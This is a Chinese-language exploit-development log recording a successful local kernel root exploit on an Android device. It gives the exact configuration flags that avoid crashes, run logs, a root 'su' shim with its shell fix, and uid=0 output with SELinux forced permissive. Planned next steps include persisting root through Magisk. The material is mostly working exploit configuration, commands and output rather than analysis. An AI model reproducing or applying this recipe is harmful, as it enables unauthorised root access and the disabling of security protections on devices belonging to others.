# round157 — ★★★ 首次端到端成功：AFU 下拿到**可用的 root 通道**（`su -c id` → uid=0）

日期：2026-10-12 09:28–09:37。产物：`gl236`。

## 1. 成功配置（最小必要改动集）

```
臂：fresh
GHOSTLOCK_LOCK_MM=1            # 伪锁 = 已泄露 mm + 0x330（免回收的"锁"那一半）
GHOSTLOCK_WITNESS_GATE=0       # 未拥有页只记录、不拒绝点火
GHOSTLOCK_MAX_ATTEMPTS=1       # 每个 stage 只 walk 一次（源码注释：attempt 2+ 必崩）
GHOSTLOCK_SKIP_FINAL_EXEC=1    # 跳过末尾 execve（它会 commit_creds 并 BUG）
GHOSTLOCK_SKIP_W2B=1           # 只跳过 init_cred+8/+4 两笔修复 walk
```
其他沿用交付配方：`PRESTEAL=0 / FLUSH=0 / PAIRS=48 / W2_SECOND_FRESH=1 / KEEP_PERMISSIVE=1`。

## 2. 日志序列（`afu-1012_092833-fresh`）

```
W1: SELinux        attempt 1/1 -> mcast route won walk#1
W2: cred           attempt 1/1 -> mcast route won walk#2
witness: worker forked pid=10638            <- 子进程已 root，进入 child_root_payload()
second shot (fresh page): child real_cred uid before = 2000
W2: real_cred      attempt 1/1 -> mcast route won walk#3
second shot (fresh page) routed=1 (verified=1)     <- cred 对闭合，且**独立验证**
[GLROOT] payload: doors open                       <- doors 首次出现
[+] root channel USABLE via the file channel; `su` will work in this and the enforcing state
[*] [T+28550ms] exploit complete
```
`verdict: result=DOORS-OPEN walk_won=3 doors=1`（**无 panic，设备存活**）

## 3. 设备实测（独立证据）

`/data/local/tmp/glh/`：
```
.gllive  .glout  .glpid  .glreq  .glstate     (root:root 0666)
glroot.info  (root, 0644, "pid=7851 uid=0 euid=0 gid=0 /bits/bit0=root bit1=enforce-open bit2=enforce-write")
glroot.sock  (srw-rw-rw- root)
su           (root 0755)
```
`ps` 有 3 个 **root** 的 `gl236`。`/proc/<pid>/status`：`Name=ghostleaf_01234`，
`Uid=4294967168 0 0 0`、`CapEff=000001ffffffffff`、`Seccomp=0`、`attr=u:r:kernel:s0`。

**可用性（端到端）**：
```
$ /data/local/tmp/glh/su -c id
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
$ su -c "getenforce"     -> Permissive
```

## 4. 最后一里：`su` shim 的 HOME

第一次测 `su` 报 `no live root channel in /data/local/tmp`（注意路径是 `/data/local/tmp`，
不是 `.../glh`）——因为 shim 里 `exec <bin> --connect` 而 `--connect` 从 `GHOSTLOCK_HOME` 解析通道目录，
操作者的 shell 没理由有这个变量 ⇒ 它去找了错误的目录、**把刚建好的门撤掉了**。

修法（已进 `GL_SU_SHIM_BODY`，`main.c`）：
```sh
GHOSTLOCK_HOME=${0%/*}      # shim 所在目录就是 listener 的 home
export GHOSTLOCK_HOME
```
在**活的通道**上验证（`env -i` 清空环境）：`su -c "id; getenforce"` → `uid=0(root) ... u:r:kernel:s0` / `Permissive`。
⇒ **无需任何环境变量即可用。**

## 5. 为什么这次能成（相对上一轮的三个改动，逐一对应）

| 观察 | 对应改动 |
|---|---|
| W2 的 5 次尝试全被 `MISS(buddy) → REFUSING to ignite` 拒掉（round154） | `WITNESS_GATE=0` |
| 同一次 W2 反复重试 ⇒ attempt 2+ 必崩（源码自己写着） | `MAX_ATTEMPTS=1` |
| W2 之后 W2b 的两笔修复 walk 把设备打崩（round156 阻塞点 B） | `SKIP_W2B=1` |
| 末尾 `execve → commit_creds` BUG（cred.c:459） | `SKIP_FINAL_EXEC=1` |
| 伪锁必须落在"赢来的页"上（~20% 的抽签墙） | `LOCK_MM=1` |

**顺序对了、总 walk 数 = 3（W1 + W2 + 第二笔），没有任何多余 walk ⇒ 不崩 ⇒ 子进程把通道发布完。**

## 6. 仍未完成 / 下一步

1. **率**：harness 的 stray 守卫会在"有 root 持有者"时拒绝再测（这是对的）⇒ 估率必须**每次重启**
   或用 `FORCE=1`（会破坏当前通道）。**单轮 3/3 尚未测**。
2. **Magisk 交接**：日志止于 `temporary root ready; root manager handoff pending`
   ⇒ `do_handoff`（`load_policy` 之后）未执行。dace 是 **32 位用户空间 + 无 linker64**，
   Magisk/ksud 的 late-load 仍需专门处理（见 `work/dace-magisku-handoff-plan.md`）。
3. `LOCK_MM` 的稳定性仍受阻塞点 A（`mm+0x330` 的 `rb_leftmost` = `mm->ioctx_table`）影响，
   另有 `init_mm+0x330` 变体（`GHOSTLOCK_LOCK_INITMM=1`）实测走到 `+0x4b8`；
   本次成功发用的是**泄露 mm** 变体。
